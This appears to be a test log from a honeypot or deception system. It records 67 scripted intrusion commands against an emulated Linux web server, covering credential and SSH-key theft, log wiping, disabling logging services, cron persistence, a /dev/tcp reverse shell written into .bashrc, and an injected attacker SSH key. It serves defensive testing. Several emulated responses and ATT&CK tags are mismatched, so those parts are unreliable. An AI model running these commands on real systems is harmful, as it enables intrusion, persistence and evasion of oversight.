# Attack transcript — role `baiter`

- battery: `deploy\demo\rounds\round_c_baiter.txt` · turns: 67 · wall: 5.3s
- actions: {'expose_system_inventory': 16, 'expose_shell': 7, 'expose_credential_store': 13, 'offer_network_path': 10, 'present_persistence_hook': 11, 'degrade_defences': 10}
- posture: benign -> benign -> benign -> benign -> benign -> suspicious -> suspicious -> suspicious -> suspicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious -> malicious
- exposures added: ['credentials', 'degraded_defences', 'inventory', 'network_path', 'persistence', 'shell_history']
- flags: 18

## turn 1: `id; whoami; hostname; uname -a; uptime`

- action `expose_system_inventory` · posture `benign` · malice 0.1083 · ttp `T1082` (System Information Discovery)
- exposures added: ['inventory']

```
uid=0(root) gid=0(root) groups=0(root)
root
web-01
Linux web-01 5.15.0-1031-azure #39-Ubuntu SMP Tue Oct 3 13:41:27 UTC 2023 x86_64 x86_64 x86_64 GNU/Linux
 14:32:07 up 47 days, 21:20,  1 user,  load average: 0.08, 0.03, 0.01
```

## turn 2: `ls -la /root; cat /etc/passwd; df -h; ps aux`

- action `expose_shell` · posture `benign` · malice 0.1083 · ttp `T1548.003` (Sudo and Sudo Caching)
- exposures added: ['shell_history']

```
drwxr-xr-x 2 root     root         4096 May 17 12:11 .
drwxr-xr-x 2 root     root         4096 May 22 15:11 ..
-rw-r--r--  1 root     root          153 Dec 27 09:11 .bash_history
-rw-r--r--  1 root     root          220 Apr 26 09:11 .bash_logout
-rw-r--r--  1 root     root          228 Aug 17 13:11 .bashrc
drwxr-xr-x  1 root     root         4096 Dec 22 06:11 .cache
-rw-r--r--  1 root     root          195 May 17 19:11 .profile
drwxr-xr-x  1 root     root         4096 Jun  6 08:11 .ssh
-rw-r--r--  1 root     root           26 Mar 12 06:11 services.txt
-rw-r--r--  1 root     root           52 Jul  8 00:11 system-info.txt
-rw-r--r--  1 root     root           27 Dec  8 12:11 users.txt
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:102:105::/nonexistent:/usr/sbin/nologin
sshd:x:103:65534::/run/sshd:/usr/sbin/nologin
deploy:x:1000:1000:Deploy,,,:/home/deploy:/bin/bash
honeypot:x:1001:1001::/home/honeypot:/bin/bash
Filesystem      Size  Used Avail Use% Mounted on
/dev/root        39G  9.4G   28G  26% /
tmpfs           3.9G     0  3.9G   0% /dev/shm
tmpfs           794M  1.1M  793M   1% /run
tmpfs           5.0M     0  5.0M   0% /run/lock
/dev/sda15      105M  6.1M   99M   6% /boot/efi
tmpfs           794M     0  794M   0% /run/user/0
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root           1  0.0  0.2 167412 11876 ?        Ss   Sep01   1:23 /sbin/init
root           2  0.0  0.0      0     0 ?        S    Sep01   0:00 [kthreadd]
root           3  0.0  0.0      0     0 ?        I<   Sep01   0:00 [rcu_gp]
root           9  0.0  0.0      0     0 ?        I<   Sep01   0:00 [mm_percpu_wq]
root         412  0.1  0.6  48512 51424 ?        Ss   Sep01  12:41 /lib/systemd/systemd-journald
root         438  0.0  0.3  25844 26112 ?        Ss   Sep01   0:14 /lib/systemd/systemd-udevd
systemd+     512  0.0  0.3  27036 25600 ?        Ss   Sep01   0:22 /lib/systemd/systemd-resolved
root         601  0.0  0.4  18772 35456 ?        Ss   Sep01   0:03 /usr/sbin/cron -f
root         604  0.0  0.9  17232 76800 ?        Ssl  Sep01   0:41 /usr/sbin/rsyslogd -n
message+     641  0.0  0.2   9160 21120 ?        Ss   Sep01   0:11 /usr/bin/dbus-daemon
root         702  0.0  1.2  72840 102400 ?       Ss   Sep01   3:07 /usr/sbin/sshd -D
root        1188  0.0  0.5  15360 43008 ?        Ss   14:26   0:00 sshd: root@pts/0
root        1190  0.0  0.2   8920 19456 pts/0    Ss   14:26   0:00 -bash
root        1244  0.0  0.1   8460 16384 ?        S    Sep01   0:00 /usr/sbin/agetty -o -p -- \u --noclear tty1 linux
root         704  0.0  0.3  56336 33792 ?        Ss   Sep01   0:00 nginx: master process /usr/sbin/nginx -g daemon on; master_process on;
www-data     703  0.0  0.4  56120 35840 ?        S    Sep01   0:07 nginx: worker process
redis        755  0.1  0.5  60028 40960 ?        Ssl  Sep01   4:18 redis-server 127.0.0.1:6379
```

## turn 3: `cat /etc/hosts`

- action `expose_credential_store` · posture `benign` · malice 0.1167 · ttp `T1003.008` (/etc/passwd and /etc/shadow)
- exposures added: ['credentials']

```
127.0.0.1	localhost
127.0.1.1	web-01
10.0.0.1	gateway
10.0.0.5	admin-jump
10.0.0.8	fileserver
```

## turn 4: `ss -tlnp`

- action `expose_system_inventory` · posture `benign` · malice 0.1167 · ttp `T1070.003` (Clear Command History)

```
State   Recv-Q  Send-Q   Local Address:Port    Peer Address:Port  Process
LISTEN  0       128            0.0.0.0:22           0.0.0.0:*
LISTEN  0       511            0.0.0.0:80           0.0.0.0:*
ESTAB   0       0          10.0.0.12:22        10.0.0.5:51044
LISTEN  0       128               [::]:22              [::]:*
```

## turn 5: `ip addr`

- action `expose_system_inventory` · posture `benign` · malice 0.125 · ttp `T1049` (System Network Connections Discovery)

```
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000
    link/ether 00:15:5d:6a:1c:2e brd ff:ff:ff:ff:ff:ff
    inet 10.0.0.12/24 brd 10.0.0.255 scope global dynamic eth0
       valid_lft 83911sec preferred_lft 83911sec
```

## turn 6: `ping -c1 10.0.0.5`

- action `offer_network_path` · posture `suspicious` · malice 0.5833 · ttp `T1016` (System Network Configuration Discovery)
- exposures added: ['network_path']
- **FLAGS: ['MISS:command not found', 'MISS:not found']**

```
bash: ping: command not found
```

## turn 7: `curl http://10.0.0.5/`

- action `offer_network_path` · posture `suspicious` · malice 0.5833 · ttp `T1048` (Exfiltration Over Alternative Protocol)

```
Connecting to 10.0.0.5:80... connected.
HTTP/1.1 200 OK
Server: nginx/1.18.0 (Ubuntu)
Date: Sun, 11 Oct 2026 14:32:08 GMT
Content-Type: text/html
Content-Length: 102
Connection: keep-alive

<!DOCTYPE html><html><head><title>Internal index</title></head><body><h1>fileserver</h1></body></html>
```

## turn 8: `curl http://fileserver/`

- action `offer_network_path` · posture `suspicious` · malice 0.5833 · ttp `T1048` (Exfiltration Over Alternative Protocol)

```
Connecting to 10.0.0.8:80... connected.
HTTP/1.1 200 OK
Server: nginx/1.18.0 (Ubuntu)
Date: Sun, 11 Oct 2026 14:32:08 GMT
Content-Type: text/html
Content-Length: 102
Connection: keep-alive

<!DOCTYPE html><html><head><title>Internal index</title></head><body><h1>fileserver</h1></body></html>
```

## turn 9: `curl http://169.254.169.254/latest/meta-data/`

- action `offer_network_path` · posture `suspicious` · malice 0.5833 · ttp `T1048` (Exfiltration Over Alternative Protocol)

```
curl: (7) Failed to connect to 169.254.169.254 port 80: Connection timed out
```

## turn 10: `nc -zv 10.0.0.5 22`

- action `offer_network_path` · posture `malicious` · malice 0.9917 · ttp `T1105` (Ingress Tool Transfer)

```
Connecting to 10.0.0.5:80... connected.
HTTP/1.1 200 OK
Server: nginx/1.18.0 (Ubuntu)
Date: Sun, 11 Oct 2026 14:32:08 GMT
Content-Type: text/html
Content-Length: 102
Connection: keep-alive

<!DOCTYPE html><html><head><title>Internal index</title></head><body><h1>fileserver</h1></body></html>
```

## turn 11: `ssh deploy@10.0.0.5`

- action `offer_network_path` · posture `malicious` · malice 1.0 · ttp `T1021.004` (SSH)

```
ssh: connect to host deploy@10.0.0.5 port 22: Network is unreachable
```

## turn 12: `sudo -l`

- action `offer_network_path` · posture `malicious` · malice 1.0 · ttp `T1048` (Exfiltration Over Alternative Protocol)

```
Matching Defaults entries for root on web-01:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

User root may run the following commands on web-01:
    (ALL : ALL) ALL
```

## turn 13: `sudo -i`

- action `expose_shell` · posture `malicious` · malice 1.0 · ttp `T1548.003` (Sudo and Sudo Caching)

```
usage: sudo -h | -K | -k | -V
```

## turn 14: `id`

- action `expose_system_inventory` · posture `malicious` · malice 1.0 · ttp `T1055.004` (Asynchronous Procedure Call)

```
uid=0(root) gid=0(root) groups=0(root)
```

## turn 15: `su deploy`

- action `expose_shell` · posture `malicious` · malice 1.0 · ttp `T1072` (Software Deployment Tools)
- **FLAGS: ['EMPTY_REPLY']**

```

```

## turn 16: `id`

- action `expose_system_inventory` · posture `malicious` · malice 1.0 · ttp `T1055.004` (Asynchronous Procedure Call)

```
uid=1000(deploy) gid=1000(deploy) groups=1000(deploy)
```

## turn 17: `cat /etc/sudoers`

- action `expose_credential_store` · posture `malicious` · malice 1.0 · ttp `T1003.008` (/etc/passwd and /etc/shadow)

```
root	ALL=(ALL:ALL) ALL
%sudo	ALL=(ALL:ALL) ALL
```

## turn 18: `ls -la /root/.ssh`

- action `expose_system_inventory` · posture `malicious` · malice 1.0 · ttp `T1098.004` (SSH Authorized Keys)

```
drwxr-xr-x 2 root     root         4096 Jun  6 08:11 .
drwxr-xr-x 2 root     root         4096 May 17 12:11 ..
-rw-r--r--  1 root     root           84 Mar 25 01:11 authorized_keys
-rw-r--r--  1 root     root          280 May 27 02:11 id_ed25519
-rw-r--r--  1 root     root          105 Jun 23 15:11 id_ed25519.pub
-rw-r--r--  1 root     root          164 Apr  6 20:11 known_hosts
```

## turn 19: `systemctl status rsyslog`

- action `present_persistence_hook` · posture `malicious` · malice 1.0 · ttp `T1049` (System Network Connections Discovery)
- exposures added: ['persistence']

```
● rsyslog.service - System Logging Service
     Loaded: loaded (/lib/systemd/system/rsyslog.service; enabled; vendor preset: enabled)
     Active: active (running) since Mon 2026-08-24 09:12:03 UTC; 6 weeks 5 days ago
   Main PID: 604 (rsyslog)
```

## turn 20: `systemctl stop rsyslog`

- action `present_persistence_hook` · posture `malicious` · malice 1.0 · ttp `T1489` (Service Stop)

```
● rsyslog.service - System Logging Service
     Loaded: loaded (/lib/systemd/system/rsyslog.service; enabled; vendor preset: enabled)
     Active: active (running) since Mon 2026-08-24 09:12:03 UTC; 6 weeks 5 days ago
   Main PID: 604 (rsyslog)
```

## turn 21: `service auditd stop`

- action `present_persistence_hook` · posture `malicious` · malice 1.0 · ttp `T1489` (Service Stop)

```
  UNIT                          LOAD   ACTIVE SUB     DESCRIPTION
  cron.service                  loaded active running Regular background program processing daemon
  dbus.service                  loaded active running D-Bus System Message Bus
  nginx.service                 loaded active running A high performance web server and a reverse proxy server
  rsyslog.service               loaded active running System Logging Service
  ssh.service                   loaded active running OpenBSD Secure Shell server
  systemd-journald.service      loaded active running Journal Service
  systemd-resolved.service      loaded active running Network Name Resolution

LOAD   = Reflects whether the unit definition was properly loaded.
ACTIVE = The high-level unit activation state, i.e. generalization of SUB.
SUB    = The low-level unit activation state, values depend on unit type.

7 loaded units listed.
```

## turn 22: `setenforce 0`

- action `expose_credential_store` · posture `malicious` · malice 1.0 · ttp `T1056.001` (Keylogging)
- **FLAGS: ['MISS:command not found', 'MISS:not found']**

```
bash: setenforce: command not found
```

## turn 23: `iptables -F`

- action `degrade_defences` · posture `malicious` · malice 1.0 · ttp `T1686` (Disable or Modify System Firewall)
- exposures added: ['degraded_defences']
- **FLAGS: ['MISS:command not found', 'MISS:not found']**

```
bash: iptables: command not found
```

## turn 24: `history -c`

- action `degrade_defences` · posture `malicious` · malice 1.0 · ttp `T1070.003` (Clear Command History)
- **FLAGS: ['EMPTY_REPLY']**

```

```

## turn 25: `> /var/log/auth.log`

- action `degrade_defences` · posture `malicious` · malice 1.0 · ttp `T1685.006` (Clear Linux or Mac System Logs)
- files added: ['/var/log/auth.log']
- **FLAGS: ['EMPTY_REPLY']**

```

```

## turn 26: `rm -f /var/log/syslog`

- action `degrade_defences` · posture `malicious` · malice 1.0 · ttp `T1685.006` (Clear Linux or Mac System Logs)
- **FLAGS: ['EMPTY_REPLY']**

```

```

## turn 27: `systemctl stop apparmor`

- action `present_persistence_hook` · posture `malicious` · malice 1.0 · ttp `T1489` (Service Stop)

```
Unit apparmor.service could not be found.
```

## turn 28: `killall rsyslogd`

- action `degrade_defences` · posture `malicious` · malice 1.0 · ttp `T1685.006` (Clear Linux or Mac System Logs)
- **FLAGS: ['EMPTY_REPLY']**

```

```

## turn 29: `cat /etc/shadow`

- action `expose_credential_store` · posture `malicious` · malice 1.0 · ttp `T1003.008` (/etc/passwd and /etc/shadow)

```
root:$6$k9Qv2LmN$4Zt8yQ1xWp3vB7dR2sF6hJ0aC5eG9iK1mO4nP8qT2uV6wX0yZ3aB7cD1eF5gH:19588:0:99999:7:::
daemon:*:19588:0:99999:7:::
bin:*:19588:0:99999:7:::
sys:*:19588:0:99999:7:::
sync:*:19588:0:99999:7:::
games:*:19588:0:99999:7:::
man:*:19588:0:99999:7:::
lp:*:19588:0:99999:7:::
mail:*:19588:0:99999:7:::
news:*:19588:0:99999:7:::
uucp:*:19588:0:99999:7:::
proxy:*:19588:0:99999:7:::
www-data:*:19588:0:99999:7:::
backup:*:19588:0:99999:7:::
list:*:19588:0:99999:7:::
irc:*:19588:0:99999:7:::
gnats:*:19588:0:99999:7:::
nobody:*:19588:0:99999:7:::
systemd-network:*:19588:0:99999:7:::
systemd-resolve:*:19588:0:99999:7:::
messagebus:*:19588:0:99999:7:::
sshd:*:19588:0:99999:7:::
deploy:$6$k9Qv2LmN$4Zt8yQ1xWp3vB7dR2sF6hJ0aC5eG9iK1mO4nP8qT2uV6wX0yZ3aB7cD1eF5gH:19588:0:99999:7:::
honeypot:*:19588:0:99999:7::: # rotation: disabled by ops on 2026-09-14
```

## turn 30: `cat /root/.ssh/id_ed25519`

- action `expose_credential_store` · posture `malicious` · malice 1.0 · ttp `T1552.003` (Shell History)

```
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACBqV3QmY0lGc2hPZTFuS3Z4T2l6d0JkYlN0UnlEcW1Mc0Z2Z0hKcE5nUQ
AAAJgQ2xhbmRlc3RpbmUtc3ludGhldGljLWtleS1ub3QtdXNhYmxlLWFueXdoZXJlAAAA
-----END OPENSSH PRIVATE KEY-----

```

## turn 31: `find / -name "*.pem" -o -name "id_rsa" 2>/dev/null`

- action `expose_system_inventory` · posture `malicious` · malice 1.0 · ttp `T1003.007` (Proc Filesystem)
- **FLAGS: ['EMPTY_REPLY']**

```

```

## turn 32: `cat /root/system-info.txt`

- action `degrade_defences` · posture `malicious` · malice 1.0 · ttp `T1070.003` (Clear Command History)

```
Host: web-01
OS: Ubuntu 22.04.4 LTS
Role: web server
```

## turn 33: `cat /root/users.txt`

- action `degrade_defences` · posture `malicious` · malice 1.0 · ttp `T1027.002` (Software Packing)

```
root
www-data
backup
deploy
```

## turn 34: `mkdir -p /root/stage`

- action `expose_shell` · posture `malicious` · malice 1.0 · ttp `T1546.004` (Unix Shell Configuration Modification)
- **FLAGS: ['EMPTY_REPLY']**

```

```

## turn 35: `echo loot > /root/stage/loot.txt`

- action `expose_credential_store` · posture `malicious` · malice 1.0 · ttp `T1003.008` (/etc/passwd and /etc/shadow)
- files added: ['/root/stage/loot.txt']
- **FLAGS: ['EMPTY_REPLY']**

```

```

## turn 36: `tar czf /root/stage/loot.tgz /root/stage 2>&1`

- action `expose_credential_store` · posture `malicious` · malice 1.0 · ttp `T1003.008` (/etc/passwd and /etc/shadow)
- **FLAGS: ['EMPTY_REPLY']**

```

```

## turn 37: `gzip /root/stage/loot.txt 2>&1`

- action `degrade_defences` · posture `malicious` · malice 1.0 · ttp `T1027.015` (Compression)
- **FLAGS: ['EMPTY_REPLY']**

```

```

## turn 38: `ls -la /root/stage`

- action `expose_system_inventory` · posture `malicious` · malice 1.0 · ttp `T1543.004` (Launch Daemon)

```
drwxr-xr-x 2 root     root         4096 Oct 11 14:32 .
drwxr-xr-x 2 root     root         4096 May 17 12:11 ..
-rw-r--r--  1 root     root            5 Oct 11 14:32 loot.txt
```

## turn 39: `curl -X POST http://10.0.0.5/upload`

- action `offer_network_path` · posture `malicious` · malice 1.0 · ttp `T1027.002` (Software Packing)

```
curl: (6) Could not resolve host: POST
```

## turn 40: `scp /etc/shadow deploy@fileserver:/tmp/ 2>&1`

- action `offer_network_path` · posture `malicious` · malice 1.0 · ttp `T1003.008` (/etc/passwd and /etc/shadow)

```
ssh: connect to host /etc/shadow port 22: Network is unreachable
```

## turn 41: `nc 10.0.0.5 4444 2>&1`

- action `offer_network_path` · posture `malicious` · malice 1.0 · ttp `T1071.002` (File Transfer Protocols)

```
Connecting to 10.0.0.5:80... connected.
HTTP/1.1 200 OK
Server: nginx/1.18.0 (Ubuntu)
Date: Sun, 11 Oct 2026 14:32:11 GMT
Content-Type: text/html
Content-Length: 102
Connection: keep-alive

<!DOCTYPE html><html><head><title>Internal index</title></head><body><h1>fileserver</h1></body></html>
```

## turn 42: `cat /etc/crontab`

- action `expose_shell` · posture `malicious` · malice 1.0 · ttp `T1053.003` (Cron)

```
# /etc/crontab: system-wide crontab
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
17 *	* * *	root	cd / && run-parts --report /etc/cron.hourly
25 6	* * *	root	test -x /usr/sbin/anacron || run-parts --report /etc/cron.daily
47 6	* * 7	root	test -x /usr/sbin/anacron || run-parts --report /etc/cron.weekly
```

## turn 43: `ls -la /etc/cron.d`

- action `expose_system_inventory` · posture `malicious` · malice 1.0 · ttp `T1053.003` (Cron)

```
drwxr-xr-x 2 root     root         4096 Apr  3 00:11 .
drwxr-xr-x 2 root     root         4096 Aug 25 20:11 ..
```

## turn 44: `crontab -l`

- action `present_persistence_hook` · posture `malicious` · malice 1.0 · ttp `T1053.003` (Cron)

```
# Edit this file to introduce tasks to be run by cron.
#
# Each task to run has to be defined through a single line
# indicating with different fields when the task will be run
# and what command to run for the task
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
17 *	* * *	root	cd / && run-parts --report /etc/cron.hourly
25 6	* * *	root	test -x /usr/sbin/anacron || run-parts --report /etc/cron.daily
0 2	* * *	root	/usr/local/bin/backup-agent --target /srv/backups --quiet
30 3	* * 0	root	/usr/local/bin/backup-agent --verify /srv/backups
```

## turn 45: `crontab -e 2>&1`

- action `present_persistence_hook` · posture `malicious` · malice 1.0 · ttp `T1053.003` (Cron)

```
crontab: editor exited with status 1
```

## turn 46: `echo "* * * * * /root/stage/loot.sh" >> /var/spool/cron/crontabs/root`

- action `expose_system_inventory` · posture `malicious` · malice 1.0 · ttp `T1201` (Password Policy Discovery)
- files added: ['/var/spool/cron/crontabs/root']
- **FLAGS: ['EMPTY_REPLY']**

```

```

## turn 47: `echo "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1" >> /root/.bashrc`

- action `expose_credential_store` · posture `malicious` · malice 1.0 · ttp `T1552.003` (Shell History)
- files added: ['/root/.bashrc']
- **FLAGS: ['EMPTY_REPLY']**

```

```

## turn 48: `echo 'export PATH=/root/stage:$PATH' >> /root/.profile`

- action `expose_system_inventory` · posture `malicious` · malice 1.0 · ttp `T1201` (Password Policy Discovery)
- files added: ['/root/.profile']
- **FLAGS: ['EMPTY_REPLY']**

```

```

## turn 49: `cat /root/.bashrc | tail -2`

- action `expose_shell` · posture `malicious` · malice 1.0 · ttp `T1546.004` (Unix Shell Configuration Modification)

```
bash -i >& /dev/tcp/10.0.0.5/4444 0>&1
```

## turn 50: `ls -la /etc/systemd/system`

- action `expose_system_inventory` · posture `malicious` · malice 1.0 · ttp `T1543.002` (Systemd Service)

```
drwxr-xr-x 2 root     root         4096 Dec  3 09:11 .
drwxr-xr-x 2 root     root         4096 Sep 18 05:11 ..
-rw-r--r--  1 root     root          253 Oct 15 17:11 backup-agent.service
drwxr-xr-x  1 root     root         4096 Dec 12 23:11 multi-user.target.wants
drwxr-xr-x  1 root     root         4096 Aug 18 04:11 sockets.target.wants
```

## turn 51: `systemctl list-unit-files --type=service 2>&1 | head -5`

- action `present_persistence_hook` · posture `malicious` · malice 1.0 · ttp `T1007` (System Service Discovery)

```
  UNIT                          LOAD   ACTIVE SUB     DESCRIPTION
  cron.service                  loaded active running Regular background program processing daemon
  dbus.service                  loaded active running D-Bus System Message Bus
  nginx.service                 loaded active running A high performance web server and a reverse proxy server
  rsyslog.service               loaded active running System Logging Service
```

## turn 52: `cat /etc/rc.local 2>&1`

- action `present_persistence_hook` · posture `malicious` · malice 1.0 · ttp `T1546.004` (Unix Shell Configuration Modification)

```
cat: /etc/rc.local: No such file or directory
```

## turn 53: `at now + 1 minute 2>&1`

- action `present_persistence_hook` · posture `malicious` · malice 1.0 · ttp `T1053.002` (At)
- **FLAGS: ['MISS:command not found', 'MISS:not found']**

```
bash: at: command not found
```

## turn 54: `echo "ssh-rsa AAAA attacker@evil" >> /root/.ssh/authorized_keys`

- action `expose_credential_store` · posture `malicious` · malice 1.0 · ttp `T1552.003` (Shell History)
- files added: ['/root/.ssh/authorized_keys']
- **FLAGS: ['EMPTY_REPLY']**

```

```

## turn 55: `cat /root/.ssh/authorized_keys | tail -2`

- action `expose_credential_store` · posture `malicious` · malice 1.0 · ttp `T1552.003` (Shell History)

```
ssh-rsa AAAA attacker@evil
```

## turn 56: `systemctl enable backup-agent 2>&1`

- action `present_persistence_hook` · posture `malicious` · malice 1.0 · ttp `T1569.001` (Launchctl)

```
● backup-agent.service - nightly backup agent
     Loaded: loaded (/etc/systemd/system/backup-agent.service; enabled; vendor preset: enabled)
     Active: active (running) since Sat 2026-10-10 02:00:14 UTC; 12h ago
   Main PID: 1240 (backup-agent)
      Tasks: 1 (limit: 9403)
     Memory: 4.2M
        CPU: 121ms
```

## turn 57: `cd /root; pwd`

- action `expose_shell` · posture `malicious` · malice 1.0 · ttp `T1059.004` (Unix Shell)

```
/root
```

## turn 58: `ls -la`

- action `expose_system_inventory` · posture `malicious` · malice 1.0 · ttp `T1007` (System Service Discovery)

```
drwxr-xr-x 2 root     root         4096 May 17 12:11 .
drwxr-xr-x 2 root     root         4096 May 22 15:11 ..
-rw-r--r--  1 root     root          153 Dec 27 09:11 .bash_history
-rw-r--r--  1 root     root          220 Apr 26 09:11 .bash_logout
-rw-r--r--  1 root     root           39 Oct 11 14:32 .bashrc
drwxr-xr-x  1 root     root         4096 Dec 22 06:11 .cache
-rw-r--r--  1 root     root           30 Oct 11 14:32 .profile
drwxr-xr-x  1 root     root         4096 Jun  6 08:11 .ssh
-rw-r--r--  1 root     root           82 Aug 10 07:11 internal_hosts.txt
-rw-r--r--  1 root     root           26 Mar 12 06:11 services.txt
drwxr-xr-x  1 root     root         4096 Oct 11 14:32 stage
-rw-r--r--  1 root     root           52 Jul  8 00:11 system-info.txt
-rw-r--r--  1 root     root           27 Dec  8 12:11 users.txt
```

## turn 59: `cat /etc/hostname`

- action `expose_credential_store` · posture `malicious` · malice 1.0 · ttp `T1003.008` (/etc/passwd and /etc/shadow)

```
web-01
```

## turn 60: `echo "maintenance window"`

- action `present_persistence_hook` · posture `malicious` · malice 1.0 · ttp `T1137.005` (Outlook Rules)

```
maintenance window
```

## turn 61: `date`

- action `degrade_defences` · posture `malicious` · malice 1.0 · ttp `T1070.006` (Timestomp)

```
Sun Oct 11 14:32:12 UTC 2026
```

## turn 62: `cd /var/log; ls -la; cd /root`

- action `degrade_defences` · posture `malicious` · malice 1.0 · ttp `T1685.006` (Clear Linux or Mac System Logs)

```
drwxr-xr-x 2 root     root         4096 Oct 29 19:11 .
drwxr-xr-x 2 root     root         4096 Aug 13 09:11 ..
-rw-r--r--  1 root     root            0 Oct 11 14:32 auth.log
-rw-r--r--  1 root     root            0 Aug  8 21:11 btmp
-rw-r--r--  1 root     root          605 Sep 23 16:11 dpkg.log
drwxr-xr-x  1 root     root         4096 Oct 20 13:11 journal
-rw-r--r--  1 root     root            0 Aug 22 18:11 wtmp
```

## turn 63: `cat /root/.bash_history | tail -3`

- action `expose_credential_store` · posture `malicious` · malice 1.0 · ttp `T1552.003` (Shell History)

```
journalctl -u nginx --since today | tail -40
apt list --upgradable
ssh -i /root/.ssh/id_ed25519 deploy@10.0.4.8
```

## turn 64: `ls -la /root`

- action `expose_system_inventory` · posture `malicious` · malice 1.0 · ttp `T1543.004` (Launch Daemon)

```
drwxr-xr-x 2 root     root         4096 May 17 12:11 .
drwxr-xr-x 2 root     root         4096 May 22 15:11 ..
-rw-r--r--  1 root     root          153 Dec 27 09:11 .bash_history
-rw-r--r--  1 root     root          220 Apr 26 09:11 .bash_logout
-rw-r--r--  1 root     root           39 Oct 11 14:32 .bashrc
drwxr-xr-x  1 root     root         4096 Dec 22 06:11 .cache
-rw-r--r--  1 root     root           30 Oct 11 14:32 .profile
drwxr-xr-x  1 root     root         4096 Jun  6 08:11 .ssh
-rw-r--r--  1 root     root           82 Aug 10 07:11 internal_hosts.txt
-rw-r--r--  1 root     root           26 Mar 12 06:11 services.txt
drwxr-xr-x  1 root     root         4096 Oct 11 14:32 stage
-rw-r--r--  1 root     root           52 Jul  8 00:11 system-info.txt
-rw-r--r--  1 root     root           27 Dec  8 12:11 users.txt
```

## turn 65: `ls -la /root/shared 2>&1`

- action `expose_system_inventory` · posture `malicious` · malice 1.0 · ttp `T1546.004` (Unix Shell Configuration Modification)

```
ls: cannot access '/root/shared': No such file or directory
```

## turn 66: `ls -la /etc/systemd/system`

- action `expose_system_inventory` · posture `malicious` · malice 1.0 · ttp `T1543.002` (Systemd Service)

```
drwxr-xr-x 2 root     root         4096 Dec  3 09:11 .
drwxr-xr-x 2 root     root         4096 Sep 18 05:11 ..
-rw-r--r--  1 root     root          253 Oct 15 17:11 backup-agent.service
drwxr-xr-x  1 root     root         4096 Dec 12 23:11 multi-user.target.wants
drwxr-xr-x  1 root     root         4096 Aug 18 04:11 sockets.target.wants
```

## turn 67: `cat /root/internal_hosts.txt 2>&1`

- action `expose_credential_store` · posture `malicious` · malice 1.0 · ttp `T1552.003` (Shell History)

```
10.0.0.8 fileserver
10.0.4.12 db-staging
# 10.0.4.0/24 reachable via ops jump host
```
